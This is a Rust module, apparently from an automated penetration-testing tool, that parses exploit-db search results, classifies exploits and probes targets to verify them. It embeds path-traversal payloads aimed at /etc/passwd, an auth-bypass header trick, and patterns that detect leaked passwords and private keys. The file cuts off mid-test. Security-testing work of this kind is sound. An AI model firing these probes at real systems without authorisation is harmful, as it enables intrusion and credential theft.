//! Deterministic Nday exploit verification from searchsploit candidates.
//!
//! `svc_probe.rs` already runs `searchsploit` against every (service, version)
//! pair it finds and appends the candidates to the recon FACTS block. But those
//! candidates are just text — whether any of them actually works against this
//! specific target was left to the LLM agents to decide and attempt. This module
//! closes that gap the same way `credtest.rs` closes it for credentials and
//! `jwt_probe.rs` for JWT tokens: deterministically, without an LLM call.
//!
//! Three escalating verification methods:
//! 1. **Nuclei CVE templates** — purpose-built, safe detection templates (4500+
//!    HTTP CVEs, 60+ network CVEs). The safest and most reliable path.
//! 2. **Local exploit-db PoC** — read the script, classify it, and for safe
//!    types (path traversal, info disclosure, auth bypass) adapt and run.
//! 3. **GitHub PoC search** — query GitHub for public PoCs when local sources
//!    have no match, as a cited hypothesis for the LLM doctrine round.
//!
//! Destructive exploit types (RCE, DoS, buffer overflow) are NEVER run — they
//! are reported as cited candidates only, the same way `privesc.rs` reports
//! GTFOBins SUID binaries without executing them.

use crate::drop_log::{DropLog, DropReason};
use crate::host_url_value_policy::{
    host_and_port, reject, safe_arg_value, safe_host, safe_url, url_host,
};
use crate::svc_probe::PortFact;

const EXPLOITDB_ROOT: &str = "/usr/share/exploitdb";

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum ExploitType {
    PathTraversal,
    AuthBypass,
    InfoDisclosure,
    RemoteCodeExec,
    LocalPrivesc,
    DoS,
    Unknown,
}

#[derive(Debug, Clone)]
pub struct ExploitCandidate {
    pub edb_id: String,
    pub title: String,
    pub path: String,
    pub cve: Option<String>,
    pub exploit_type: ExploitType,
}

#[derive(Debug, Clone, Default)]
pub struct NdayFacts {
    pub loot: Vec<String>,
    pub evidence: String,
    pub hypotheses: Vec<String>,
}

/// One argv-only verification call plus the Rust glue that frames its output.
#[derive(Debug, Clone)]
pub(crate) struct NdayStep {
    pub before: Vec<String>,
    pub program: &'static str,
    pub args: Vec<String>,
    pub capture_code_label: Option<&'static str>,
    pub after: Vec<String>,
}

/// Extract all CVE identifiers from free text.
pub fn extract_cves(text: &str) -> Vec<String> {
    let re = regex::Regex::new(r"CVE-\d{4}-\d{4,7}").unwrap();
    let mut cves: Vec<String> = re.find_iter(text).map(|m| m.as_str().to_string()).collect();
    cves.sort();
    cves.dedup();
    cves
}

/// Where a nuclei template collection may live.
///
/// This list used to be three literals, one of which was
/// `/Users/joas/nuclei-templates` — a developer's own home directory, in
/// shipped code. `find_nuclei_template` therefore returned None for every
/// other user and on every Linux host that is not running as root, and
/// `probe_nday` skips nuclei verification when it gets None: n-day
/// verification silently did nothing for everyone but one account on one
/// laptop. The accompanying test was green only on that laptop, which is how
/// it survived — the first CI run on Linux failed it.
fn template_roots() -> Vec<String> {
    let over = std::env::var("NEUROSPLOIT_NUCLEI_TEMPLATES").ok();
    let home = std::env::var("HOME").ok().or_else(|| std::env::var("USERPROFILE").ok());
    template_roots_from(over.as_deref(), home.as_deref())
}

/// The pure part, so the property can be tested without mutating the
/// process environment — which is shared, and makes parallel tests race each
/// other instead of exercising the code.
fn template_roots_from(override_dir: Option<&str>, home: Option<&str>) -> Vec<String> {
    let mut roots: Vec<String> = Vec::new();
    let clean = |v: &str| v.trim().trim_end_matches('/').to_string();
    // An explicit override wins, for a collection unpacked somewhere odd.
    if let Some(v) = override_dir.map(clean).filter(|v| !v.is_empty()) {
        roots.push(v);
    }
    // Where nuclei itself puts them, for whoever is actually running.
    if let Some(h) = home.map(clean).filter(|h| !h.is_empty()) {
        roots.push(format!("{h}/nuclei-templates"));
    }
    // Running as root, and the sandbox image's root.
    roots.push("/root/nuclei-templates".to_string());
    roots.push("/private/var/root/nuclei-templates".to_string());
    roots.push("/usr/share/nuclei-templates".to_string());
    roots.dedup();
    roots
}

/// Find a nuclei CVE template on disk. Checks standard locations.
pub fn find_nuclei_template(cve: &str) -> Option<String> {
    let re = regex::Regex::new(r"CVE-(\d{4})-\d+").unwrap();
    let year = re.captures(cve)?.get(1)?.as_str();
    let cve_lower = cve.to_lowercase();
    for base in template_roots() {
        for sub in ["http/cves", "network/cves"] {
            let path = format!("{base}/{sub}/{year}/{cve_lower}.yaml");
            if std::path::Path::new(&path).exists() { return Some(path); }
        }
    }
    None
}

fn base_url(host: &str, port: u16, drops: &DropLog) -> Option<String> {
    if !safe_host(host) {
        reject(drops, DropReason::UnsafeHost);
        return None;
    }
    let (h, actual) = match host_and_port(host, Some(port)) {
        Ok(v) => v,
        Err(_) => {
            reject(drops, DropReason::UnsafeValue);
            return None;
        }
    };
    let p = actual.unwrap_or(port);
    let scheme = if p == 443 || p == 8443 { "https" } else { "http" };
    let default_port = (scheme == "http" && p == 80) || (scheme == "https" && p == 443);
    let hp = url_host(&h);
    let base = if default_port {
        format!("{scheme}://{hp}")
    } else {
        format!("{scheme}://{hp}:{p}")
    };
    if !safe_url(&base) {
        reject(drops, DropReason::UnsafeUrl);
        return None;
    }
    Some(base)
}

/// Build a nuclei argv command for a specific CVE template.
pub fn nuclei_command(
    template: &str,
    host: &str,
    port: u16,
    timeout: u64,
    drops: &DropLog,
) -> Option<(&'static str, Vec<String>)> {
    if !safe_arg_value(template) || template.is_empty() {
        reject(drops, DropReason::UnsafeValue);
        return None;
    }
    let target = base_url(host, port, drops)?;
    let timeout_s = timeout.to_string();
    Some((
        "nuclei",
        vec![
            "-t".into(),
            template.into(),
            "-u".into(),
            target,
            "-silent".into(),
            "-nc".into(),
            "-timeout".into(),
            timeout_s,
        ],
    ))
}

/// Build a GitHub PoC search argv command for a CVE.
pub fn github_poc_search_command(
    cve: &str,
    drops: &DropLog,
) -> Option<(&'static str, Vec<String>)> {
    let valid = regex::Regex::new(r"^CVE-\d{4}-\d{4,7}$").unwrap().is_match(cve);
    if !valid {
        reject(drops, DropReason::UnsafeValue);
        return None;
    }
    let query = format!("search/repositories?q={cve}+poc+exploit&sort=stars&per_page=3");
    let jq = ".items[:3] | .[] | \"\\(.full_name) ★\\(.stargazers_count) \\(.html_url)\"";
    Some((
        "gh",
        vec!["api".into(), query, "--jq".into(), jq.into()],
    ))
}

/// Classify an exploit from its title and (optionally) its file content.
/// Conservative: anything ambiguous returns `Unknown` and is skipped.
pub fn classify_exploit(title: &str, content: &str) -> ExploitType {
    let t = title.to_ascii_lowercase();
    let c = content.to_ascii_lowercase();

    // DoS first — never run
    if t.contains("denial of service") || t.contains(" dos ") || t.contains(" dos)")
        || t.contains("crash") || t.contains("buffer overflow") || t.contains("stack overflow")
        || t.contains("heap overflow") || t.contains("segfault")
    {
        return ExploitType::DoS;
    }

    // Local privilege escalation — needs a foothold, skip
    if (t.contains("privilege escalation") || t.contains("privesc")) && t.contains("local") {
        return ExploitType::LocalPrivesc;
    }
    if t.starts_with("linux kernel") && (t.contains("escalation") || t.contains("root")) {
        return ExploitType::LocalPrivesc;
    }

    // Path traversal / LFI — safe to auto-verify with a read
    if t.contains("path traversal") || t.contains("directory traversal")
        || t.contains("file inclusion") || t.contains("lfi")
        || t.contains("file read") || t.contains("arbitrary file")
    {
        return ExploitType::PathTraversal;
    }

    // Auth bypass — safe to auto-verify
    if t.contains("auth bypass") || t.contains("authentication bypass")
        || t.contains("unauthorized access") || t.contains("access control bypass")
    {
        return ExploitType::AuthBypass;
    }

    // Info disclosure — safe to auto-verify
    if t.contains("information disclosure") || t.contains("info disclosure")
        || t.contains("info leak") || t.contains("information leak")
        || t.contains("sensitive data") || t.contains("source code disclosure")
    {
        return ExploitType::InfoDisclosure;
    }

    // RCE — only flag, never auto-run without explicit sandbox
    if t.contains("remote code execution") || t.contains(" rce")
        || t.contains("command execution") || t.contains("command injection")
        || t.contains("code execution") || t.contains("shell upload")
        || t.contains("backdoor")
    {
        return ExploitType::RemoteCodeExec;
    }

    // Fall back to content-based classification for unlabeled exploits
    if c.contains("/etc/passwd") || c.contains("../") || c.contains("..\\") {
        return ExploitType::PathTraversal;
    }

    ExploitType::Unknown
}

/// Parse searchsploit's tabular output into structured candidates.
///
/// Format: `Exploit Title | Path` with a separator line of dashes.
pub fn parse_searchsploit(output: &str) -> Vec<ExploitCandidate> {
    let mut candidates = Vec::new();
    let cve_re = regex::Regex::new(r"CVE-\d{4}-\d{4,}").unwrap();

    for line in output.lines() {
        let trimmed = line.trim();
        if trimmed.is_empty() || trimmed.starts_with('-') || trimmed.starts_with("Exploit Title")
            || trimmed.starts_with("Shellcodes:") || trimmed.starts_with("Papers:")
        {
            continue;
        }
        let Some((title_part, path_part)) = trimmed.rsplit_once('|') else { continue };
        let title = title_part.trim().to_string();
        let path = path_part.trim().to_string();
        if path.is_empty() || title.is_empty() {
            continue;
        }

        // Extract EDB ID from the filename: `exploits/.../49757.py` → `49757`
        let edb_id = std::path::Path::new(&path)
            .file_stem()
            .and_then(|s| s.to_str())
            .unwrap_or("")
            .to_string();
        if edb_id.is_empty() || !edb_id.chars().all(|c| c.is_ascii_digit()) {
            continue;
        }

        let cve = cve_re.find(&title).map(|m| m.as_str().to_string());
        let exploit_type = classify_exploit(&title, "");

        candidates.push(ExploitCandidate { edb_id, title, path, cve, exploit_type });
    }
    candidates
}

/// Extract traversal paths from a PoC file's content.
/// Looks for URL patterns containing `../` sequences.
fn extract_traversal_paths(content: &str) -> Vec<String> {
    let re = regex::Regex::new(r#"["'/]((?:[^"'\s]*\.\./)+[^"'\s]*)"#).unwrap();
    let mut paths: Vec<String> = Vec::new();
    for cap in re.captures_iter(content) {
        let p = cap[1].to_string();
        if p.len() > 3 && !paths.contains(&p) {
            paths.push(p);
        }
    }
    // Also look for common hardcoded traversal payloads via assignment
    let payload_re = regex::Regex::new(r#"(?:payload|path|url|uri|traversal)\s*=\s*["']([^"']+\.\./[^"']+)["']"#).unwrap();
    for cap in payload_re.captures_iter(content) {
        let p = cap[1].to_string();
        if !paths.contains(&p) {
            paths.push(p);
        }
    }
    if paths.is_empty() {
        // Fallback: scan for lines with the classic `../../../../etc/passwd` pattern
        let fallback_re = regex::Regex::new(r"((?:\.\./){2,}(?:etc/passwd|etc/shadow|windows/win\.ini|windows/system32))").unwrap();
        for cap in fallback_re.captures_iter(content) {
            let p = cap[1].to_string();
            if !paths.contains(&p) {
                paths.push(p);
            }
        }
    }
    paths
}

/// Extract an endpoint path from a PoC file for auth-bypass / info-disclosure.
/// Looks for URL paths in the script that look like the bypass target.
fn extract_endpoint_paths(content: &str) -> Vec<String> {
    let re = regex::Regex::new(r#"["'](/[a-zA-Z0-9_./-]{2,80})"#).unwrap();
    let mut paths: Vec<String> = Vec::new();
    let skip = ["/bin/", "/usr/", "/etc/", "/tmp/", "/var/", "/dev/", "/proc/", "/sys/"];
    for cap in re.captures_iter(content) {
        let p = cap[1].to_string();
        if skip.iter().any(|s| p.starts_with(s)) { continue; }
        if p.contains("..") { continue; }
        if !paths.contains(&p) {
            paths.push(p);
        }
    }
    paths
}

fn curl_step(
    url: String,
    before: Vec<String>,
    capture: Option<&'static str>,
    after: Vec<&'static str>,
) -> NdayStep {
    NdayStep {
        before,
        program: "curl",
        args: vec![
            "-sk".into(),
            "-m".into(),
            "5".into(),
            "-o".into(),
            if capture.is_some() { "/dev/null".into() } else { "-".into() },
            "-w".into(),
            if capture.is_some() {
                "%{http_code}".into()
            } else {
                "\\nHTTP_CODE:%{http_code}".into()
            },
            url,
        ],
        capture_code_label: capture,
        after: after.into_iter().map(String::from).collect(),
    }
}

/// Build non-destructive verification argv steps for a safe exploit type.
/// Returns `None` for any type that should not be auto-tested.
pub fn build_verification_command(
    candidate: &ExploitCandidate,
    fact: &PortFact,
    host: &str,
    content: &str,
    drops: &DropLog,
) -> Option<Vec<NdayStep>> {
    match candidate.exploit_type {
        ExploitType::DoS | ExploitType::LocalPrivesc | ExploitType::RemoteCodeExec | ExploitType::Unknown => {
            return None;
        }
        _ => {}
    }

    let base = base_url(host, fact.port, drops)?;

    match candidate.exploit_type {
        ExploitType::PathTraversal => {
            let traversals = extract_traversal_paths(content);
            let mut steps = Vec::new();
            if traversals.is_empty() {
                for p in [
                    "/..%2f..%2f..%2f..%2f..%2fetc/passwd",
                    "/%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd",
                    "/....//....//....//....//etc/passwd",
                    "/cgi-bin/../../../../etc/passwd",
                    "/icons/../../../../etc/passwd",
                ] {
                    let url = format!("{base}{p}");
                    if !safe_url(&url) {
                        reject(drops, DropReason::UnsafeUrl);
                        continue;
                    }
                    steps.push(curl_step(url, vec![format!("PATH={p}")], None, vec!["---"]));
                }
            } else {
                for tpath in traversals.iter().take(5) {
                    let url = if tpath.starts_with('/') {
                        format!("{base}{tpath}")
                    } else {
                        format!("{base}/{tpath}")
                    };
                    if !safe_url(&url) {
                        reject(drops, DropReason::UnsafeUrl);
                        continue;
                    }
                    steps.push(curl_step(url, vec![format!("PROBE: {tpath}")], None, vec!["---"]));
                }
            }
            (!steps.is_empty()).then_some(steps)
        }
        ExploitType::AuthBypass => {
            let endpoints = extract_endpoint_paths(content);
            if endpoints.is_empty() {
                return None;
            }
            let mut steps = Vec::new();
            for ep in endpoints.iter().take(5) {
                let url = format!("{base}{ep}");
                if !safe_url(&url) {
                    reject(drops, DropReason::UnsafeUrl);
                    continue;
                }
                steps.push(curl_step(
                    url.clone(),
                    vec![format!("ENDPOINT: {ep}")],
                    Some("BASELINE_CODE="),
                    vec![],
                ));
                let mut bypass = curl_step(url, vec![], None, vec!["---"]);
                bypass.args.push("-H".into());
                bypass.args.push("X-Forwarded-For: 127.0.0.1".into());
                bypass.args.push("-H".into());
                bypass.args.push(format!("X-Original-URL: {ep}"));
                steps.push(bypass);
            }
            (!steps.is_empty()).then_some(steps)
        }
        ExploitType::InfoDisclosure => {
            let endpoints = extract_endpoint_paths(content);
            if endpoints.is_empty() {
                return None;
            }
            let mut steps = Vec::new();
            for ep in endpoints.iter().take(5) {
                let url = format!("{base}{ep}");
                if !safe_url(&url) {
                    reject(drops, DropReason::UnsafeUrl);
                    continue;
                }
                steps.push(curl_step(url, vec![format!("ENDPOINT: {ep}")], None, vec!["---"]));
            }
            (!steps.is_empty()).then_some(steps)
        }
        _ => None,
    }
}

/// Check whether probe output proves the vulnerability.
pub fn verify_output(exploit_type: &ExploitType, output: &str) -> bool {
    let lower = output.to_ascii_lowercase();
    match exploit_type {
        ExploitType::PathTraversal => {
            // Positive signals: Unix password file, Windows ini, shadow hashes
            let has_passwd = output.contains("root:x:0:0:") || output.contains("root:$");
            let has_shadow = output.contains(":$6$") || output.contains(":$y$") || output.contains(":$5$");
            let has_winini = lower.contains("[extensions]") || lower.contains("[mci extensions]");
            let has_etc_content = output.contains("daemon:") && output.contains("nobody:");
            (has_passwd || has_shadow || has_winini || has_etc_content)
                && !lower.contains("404 not found")
                && !lower.contains("400 bad request")
        }
        ExploitType::AuthBypass => {
            // The baseline was 401/403 but the bypass returned 200 with content
            let has_baseline_deny = lower.contains("baseline_code=401") || lower.contains("baseline_code=403");
            let has_bypass_ok = lower.contains("http_code:200");
            has_baseline_deny && has_bypass_ok
        }
        ExploitType::InfoDisclosure => {
            // Sensitive data patterns in the response
            let sensitive = lower.contains("password") || lower.contains("secret_key")
                || lower.contains("api_key") || lower.contains("apikey")
                || lower.contains("database") || lower.contains("db_host")
                || lower.contains("private_key") || lower.contains("aws_access")
                || lower.contains("connectionstring") || lower.contains("jdbc:")
                || lower.contains("mongodb://") || lower.contains("mysql://")
                || lower.contains("postgres://") || lower.contains("redis://")
                || output.contains("BEGIN RSA PRIVATE KEY")
                || output.contains("BEGIN OPENSSH PRIVATE KEY");
            let not_error = !lower.contains("404 not found") && !lower.contains("403 forbidden");
            sensitive && not_error
        }
        _ => false,
    }
}

/// Read a PoC file from the local exploit-db mirror.
fn read_poc(path: &str) -> Option<String> {
    let full = format!("{EXPLOITDB_ROOT}/{path}");
    std::fs::read_to_string(&full).ok()
}

/// Re-classify a candidate after reading the actual PoC content (the initial
/// classification is title-only; content can refine it).
fn reclassify(candidate: &mut ExploitCandidate, content: &str) {
    // Only reclassify Unknown — if the title already gave a clear type, trust it
    if candidate.exploit_type != ExploitType::Unknown {
        return;
    }
    candidate.exploit_type = classify_exploit(&candidate.title, content);
}

/// Main entry point: given svc_probe PortFacts and their raw searchsploit
/// blocks, parse → classify → build → run → verify for every safe candidate.
pub async fn probe_nday<F, Fut>(
    facts: &[PortFact],
    searchsploit_blocks: &str,
    host: &str,
    timeout_secs: u64,
    drops: &DropLog,
    runner: F,
) -> NdayFacts
where
    F: Fn((String, Vec<String>)) -> Fut,
    Fut: std::future::Future<Output = Option<String>>,
{
    let mut result = NdayFacts::default();
    if !safe_host(host) {
        reject(drops, DropReason::UnsafeHost);
        return result;
    }
    let mut candidates = parse_searchsploit(searchsploit_blocks);

    if candidates.is_empty() && facts.is_empty() {
        return result;
    }

    // --- Phase 1: Nuclei CVE templates (safest, most reliable) ---
    let all_cves = extract_cves(searchsploit_blocks);
    let mut nuclei_verified: Vec<String> = Vec::new();
    for cve in &all_cves {
        if let Some(tmpl) = find_nuclei_template(cve) {
            for fact in facts {
                let Some((p, a)) = nuclei_command(&tmpl, host, fact.port, timeout_secs, drops) else { continue };
                if let Some(out) = runner((p.to_string(), a)).await {
                    let trimmed = out.trim();
                    if !trimmed.is_empty() && !trimmed.contains("No results") && !trimmed.contains("[ERR]") {
                        nuclei_verified.push(cve.clone());
                        result.loot.push(format!(
                            "vuln:{cve}@{host}:{} — VERIFIED via nuclei template, {}: {}",
                            fact.port, fact.service, trimmed.lines().next().unwrap_or(trimmed)
                        ));
                        result.evidence.push_str(&format!(
                            "NUCLEI {cve} on {host}:{} ({}):\n{}\n\n",
                            fact.port, fact.service, trimmed.chars().take(2000).collect::<String>()
                        ));
                    }
                }
            }
        }
    }

    // --- Phase 2: Local exploit-db PoC verification ---
    // Build a port→fact lookup
    let fact_by_port: std::collections::HashMap<u16, &PortFact> =
        facts.iter().map(|f| (f.port, f)).collect();

    for candidate in &mut candidates {
        if let Some(ref cve) = candidate.cve {
            if nuclei_verified.contains(cve) { continue; }
        }
        let content = read_poc(&candidate.path).unwrap_or_default();
        reclassify(candidate, &content);

        // Report unsafe types as cited hypotheses (same pattern as privesc/GTFOBins)
        match candidate.exploit_type {
            ExploitType::RemoteCodeExec => {
                let cve_tag = candidate.cve.as_deref().unwrap_or("no-CVE");
                result.evidence.push_str(&format!(
                    "CANDIDATE (not auto-tested — RCE): EDB-{} {} [{}]\n",
                    candidate.edb_id, candidate.title, cve_tag
                ));
                result.loot.push(format!(
                    "nday-candidate:{host} EDB-{} {} [{}] — RCE exploit exists in exploit-db, NOT auto-tested (destructive)",
                    candidate.edb_id, candidate.title, cve_tag
                ));
                continue;
            }
            ExploitType::DoS | ExploitType::LocalPrivesc | ExploitType::Unknown => {
                result.evidence.push_str(&format!(
                    "SKIPPED ({}): EDB-{} {}\n",
                    match candidate.exploit_type {
                        ExploitType::DoS => "DoS — never run",
                        ExploitType::LocalPrivesc => "local privesc — needs foothold",
                        _ => "unclassified — conservative skip",
                    },
                    candidate.edb_id, candidate.title,
                ));
                continue;
            }
            _ => {}
        }

        // Find the matching port fact for this candidate
        let fact = if let Some(f) = find_matching_fact(facts, &candidate.title) {
            f
        } else if let Some(f) = fact_by_port.values().next() {
            // Fallback: if only one HTTP-ish port, use it
            f
        } else {
            result.evidence.push_str(&format!(
                "SKIPPED (no matching port): EDB-{} {}\n",
                candidate.edb_id, candidate.title
            ));
            continue;
        };

        let steps = match build_verification_command(candidate, fact, host, &content, drops) {
            Some(c) => c,
            None => {
                result.evidence.push_str(&format!(
                    "SKIPPED (no verification command built): EDB-{} {}\n",
                    candidate.edb_id, candidate.title
                ));
                continue;
            }
        };

        result.evidence.push_str(&format!(
            "TESTING EDB-{} {} on {}:{}...\n",
            candidate.edb_id, candidate.title, host, fact.port
        ));

        let mut combined = String::new();
        let mut any_out = false;
        for step in &steps {
            let out = runner((step.program.to_string(), step.args.clone())).await;
            for b in &step.before {
                combined.push_str(b);
                combined.push('\n');
            }
            if let Some(o) = out {
                any_out = true;
                if let Some(label) = step.capture_code_label {
                    combined.push_str(label);
                    combined.push_str(o.trim());
                    combined.push('\n');
                } else {
                    combined.push_str(&o);
                    if !o.ends_with('\n') {
                        combined.push('\n');
                    }
                }
            }
            for a in &step.after {
                combined.push_str(a);
                combined.push('\n');
            }
        }
        if any_out {
            let output = combined;
            let clipped: String = output.chars().take(3000).collect();
            result.evidence.push_str(&format!("output:\n{}\n", clipped.trim_end()));

            if verify_output(&candidate.exploit_type, &output) {
                let cve_tag = candidate.cve.as_deref().unwrap_or("no-CVE");
                let type_label = match candidate.exploit_type {
                    ExploitType::PathTraversal => "path-traversal",
                    ExploitType::AuthBypass => "auth-bypass",
                    ExploitType::InfoDisclosure => "info-disclosure",
                    _ => "nday",
                };
                result.loot.push(format!(
                    "vuln:{host}:{} via nday-{type_label} EDB-{} [{}] — VERIFIED, {} on port {} confirmed exploitable",
                    fact.port, candidate.edb_id, cve_tag, candidate.title, fact.port
                ));
            }
        }
    }

    // --- Phase 3: GitHub PoC search for unverified CVEs ---
    let verified_cves: Vec<String> = result.loot.iter()
        .filter_map(|l| {
            regex::Regex::new(r"CVE-\d{4}-\d+").ok()?.find(l).map(|m| m.as_str().to_string())
        })
        .collect();
    for cve in &all_cves {
        if verified_cves.contains(cve) { continue; }
        let Some((p, a)) = github_poc_search_command(cve, drops) else { continue };
        if let Some(out) = runner((p.to_string(), a)).await {
            let trimmed = out.trim();
            if !trimmed.is_empty() && !trimmed.contains("Could not") && !trimmed.contains("error") && !trimmed.contains("gh:") {
                result.hypotheses.push(format!(
                    "nday-github-poc:{cve}@{host} — public PoC(s) on GitHub: {}",
                    trimmed.lines().take(3).collect::<Vec<_>>().join("; ")
                ));
            }
        }
    }

    result
}

/// Match a searchsploit title to a port fact by looking for the service name
/// or a known product name in the title.
fn find_matching_fact<'a>(facts: &'a [PortFact], title: &str) -> Option<&'a PortFact> {
    let lower = title.to_ascii_lowercase();
    // Try exact service match first
    for f in facts {
        let svc = f.service.to_ascii_lowercase();
        let ver = f.version.to_ascii_lowercase();
        if !svc.is_empty() && svc != "unknown" && lower.contains(&svc) {
            return Some(f);
        }
        // Match product names from the version string (e.g. "Apache" in "Apache httpd 2.4.49")
        for word in ver.split_whitespace() {
            if word.len() >= 4 && lower.contains(&word.to_ascii_lowercase()) {
                return Some(f);
            }
        }
    }
    // Fallback: HTTP-based exploits match any HTTP port
    if lower.contains("http") || lower.contains("web") || lower.contains("apache")
        || lower.contains("nginx") || lower.contains("iis") || lower.contains("tomcat")
    {
        return facts.iter().find(|f| {
            let s = f.service.to_ascii_lowercase();
            s.contains("http") || f.port == 80 || f.port == 443 || f.port == 8080 || f.port == 8443
        });
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn parses_searchsploit_tabular_output() {
        let output = "\
Exploit Title                                      |  Path
-------------------------------------------------- | ----------------------------
Apache 2.4.49 - Path Traversal                     | exploits/linux/remote/50383.sh
Apache 2.4.49/50 - Remote Code Execution            | exploits/linux/remote/50512.py
vsftpd 2.3.4 - Backdoor Command Execution          | exploits/unix/remote/49757.py\n";
        let candidates = parse_searchsploit(output);
        assert_eq!(candidates.len(), 3);
        assert_eq!(candidates[0].edb_id, "50383");
        assert_eq!(candidates[0].exploit_type, ExploitType::PathTraversal);
        assert_eq!(candidates[1].exploit_type, ExploitType::RemoteCodeExec);
    }

    #[test]
    fn classifies_exploit_types_from_title() {
        assert_eq!(classify_exploit("Apache 2.4.49 - Path Traversal", ""), ExploitType::PathTraversal);
        assert_eq!(classify_exploit("WordPress Plugin - Authentication Bypass", ""), ExploitType::AuthBypass);
        assert_eq!(classify_exploit("OpenSSH 7.7 - Denial of Service", ""), ExploitType::DoS);
        assert_eq!(classify_exploit("Linux Kernel 5.8 - Local Privilege Escalation", ""), ExploitType::LocalPrivesc);
        assert_eq!(classify_exploit("Apache 2.4.50 - Remote Code Execution (RCE)", ""), ExploitType::RemoteCodeExec);
        assert_eq!(classify_exploit("phpMyAdmin - Information Disclosure", ""), ExploitType::InfoDisclosure);
    }

    #[test]
    fn content_based_reclassification_catches_traversal() {
        let _c = ExploitCandidate {
            edb_id: "1".into(), title: "Some Tool - Arbitrary File".into(),
            path: "x".into(), cve: None, exploit_type: ExploitType::Unknown,
        };
        // "arbitrary file" in the title already triggers PathTraversal via classify_exploit
        // But let's test content-based fallback for a truly ambiguous title
        let mut c2 = ExploitCandidate {
            edb_id: "2".into(), title: "FooApp 1.0 - Vulnerability".into(),
            path: "x".into(), cve: None, exploit_type: ExploitType::Unknown,
        };
        reclassify(&mut c2, "payload = '../../../../etc/passwd'");
        assert_eq!(c2.exploit_type, ExploitType::PathTraversal);
    }

    fn drops() -> DropLog {
        let (tx, _rx) = tokio::sync::mpsc::channel(8);
        DropLog::new(tx)
    }

    #[test]
    fn dos_and_local_privesc_never_get_a_command() {
        let d = drops();
        let dos = ExploitCandidate {
            edb_id: "1".into(), title: "DoS".into(), path: "x".into(),
            cve: None, exploit_type: ExploitType::DoS,
        };
        let fact = PortFact { port: 80, proto: "tcp".into(), service: "http".into(), version: "Apache 2.4.49".into() };
        assert!(build_verification_command(&dos, &fact, "10.0.0.5", "", &d).is_none());

        let privesc = ExploitCandidate {
            edb_id: "2".into(), title: "privesc".into(), path: "x".into(),
            cve: None, exploit_type: ExploitType::LocalPrivesc,
        };
        assert!(build_verification_command(&privesc, &fact, "10.0.0.5", "", &d).is_none());

        let rce = ExploitCandidate {
            edb_id: "3".into(), title: "rce".into(), path: "x".into(),
            cve: None, exploit_type: ExploitType::RemoteCodeExec,
        };
        assert!(build_verification_command(&rce, &fact, "10.0.0.5", "", &d).is_none());
    }

    #[test]
    fn path_traversal_verification_detects_etc_passwd() {
        assert!(verify_output(&ExploitType::PathTraversal, "root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\nnobody:x:65534:65534:"));
        assert!(!verify_output(&ExploitType::PathTraversal, "404 Not Found"));
        assert!(!verify_output(&ExploitType::PathTraversal, ""));
    }

    #[test]
    fn auth_bypass_needs_baseline_deny_and_bypass_ok() {
        let good = "BASELINE_CODE=403\nsome data\nHTTP_CODE:200";
        assert!(verify_output(&ExploitType::AuthBypass, good));
        // Both 200 → not a bypass
        let both_ok = "BASELINE_CODE=200\ndata\nHTTP_CODE:200";
        assert!(!verify_output(&ExploitType::AuthBypass, both_ok));
    }

    #[test]
    fn info_disclosure_detects_sensitive_data() {
        assert!(verify_output(&ExploitType::InfoDisclosure, "DB_HOST=localhost\npassword=hunter2\nHTTP_CODE:200"));
        assert!(verify_output(&ExploitType::InfoDisclosure, "-----BEGIN RSA PRIVATE KEY-----\nMIIE..."));
        assert!(!verify_output(&ExploitType::InfoDisclosure, "Welcome to our website"));
        assert!(!verify_output(&ExploitType::InfoDisclosure, "404 not found"));
    }

    #[test]
    fn path_traversal_builds_curl_command() {
        let d = drops();
        let c = ExploitCandidate {
            edb_id: "50383".into(), title: "Apache - Path Traversal".into(),
            path: "x".into(), cve: None, exploit_type: ExploitType::PathTraversal,
        };
        let fact = PortFact { port: 8080, proto: "tcp".into(), service: "http".into(), version: "Apache 2.4.49".into() };
        let content = r#"url = target + "/cgi-bin/../../../../etc/passwd""#;
        let steps = build_verification_command(&c, &fact, "10.0.0.5", content, &d).unwrap();
        assert_eq!(steps.len(), 1);
        assert_eq!(steps[0].program, "curl");
        assert!(steps[0].args.iter().any(|a| a == "http://10.0.0.5:8080/cgi-bin/../../../../etc/passwd"));
        assert!(steps[0].before.iter().any(|b| b == "PROBE: /cgi-bin/../../../../etc/passwd"));
    }

    #[test]
    fn https_ports_use_https_scheme() {
        let d = drops();
        let c = ExploitCandidate {
            edb_id: "1".into(), title: "X - Path Traversal".into(),
            path: "x".into(), cve: None, exploit_type: ExploitType::PathTraversal,
        };
        let fact = PortFact { port: 443, proto: "tcp".into(), service: "https".into(), version: "nginx".into() };
        let steps = build_verification_command(&c, &fact, "10.0.0.5", "url = '/../../../etc/passwd'", &d).unwrap();
        let url = steps[0].args.last().unwrap();
        assert_eq!(url, "https://10.0.0.5/../../../etc/passwd");
        assert!(!url.contains(":443"));
    }

    #[test]
    fn extracts_traversal_paths_from_poc_content() {
        let content = r#"
import requests
target = sys.argv[1]
path = "/cgi-bin/../../../../etc/passwd"
r = requests.get(target + path)
"#;
        let paths = extract_traversal_paths(content);
        assert!(!paths.is_empty());
        assert!(paths.iter().any(|p| p.contains("etc/passwd")));
    }

    #[test]
    fn extracts_endpoint_paths_from_poc_content() {
        let content = r#"
url = target + "/admin/config.php"
r = requests.get(url)
backup = target + "/backup/db.sql"
"#;
        let paths = extract_endpoint_paths(content);
        assert!(paths.iter().any(|p| p.contains("/admin/config.php")));
        assert!(paths.iter().any(|p| p.contains("/backup/db.sql")));
    }

    #[test]
    fn find_matching_fact_matches_by_service_name() {
        let facts = vec![
            PortFact { port: 22, proto: "tcp".into(), service: "ssh".into(), version: "OpenSSH 8.2".into() },
            PortFact { port: 80, proto: "tcp".into(), service: "http".into(), version: "Apache httpd 2.4.49".into() },
        ];
        let f = find_matching_fact(&facts, "Apache 2.4.49 - Path Traversal").unwrap();
        assert_eq!(f.port, 80);
    }

    #[test]
    fn find_matching_fact_falls_back_to_http_port_for_web_exploits() {
        let facts = vec![
            PortFact { port: 22, proto: "tcp".into(), service: "ssh".into(), version: "OpenSSH 8.2".into() },
            PortFact { port: 8080, proto: "tcp".into(), service: "http-proxy".into(), version: "Jetty 9.4".into() },
        ];
        let f = find_matching_fact(&facts, "Jetty Web Server - Information Disclosure").unwrap();
        assert_eq!(f.port, 8080);
    }

    #[test]
    fn cve_is_extracted_from_title() {
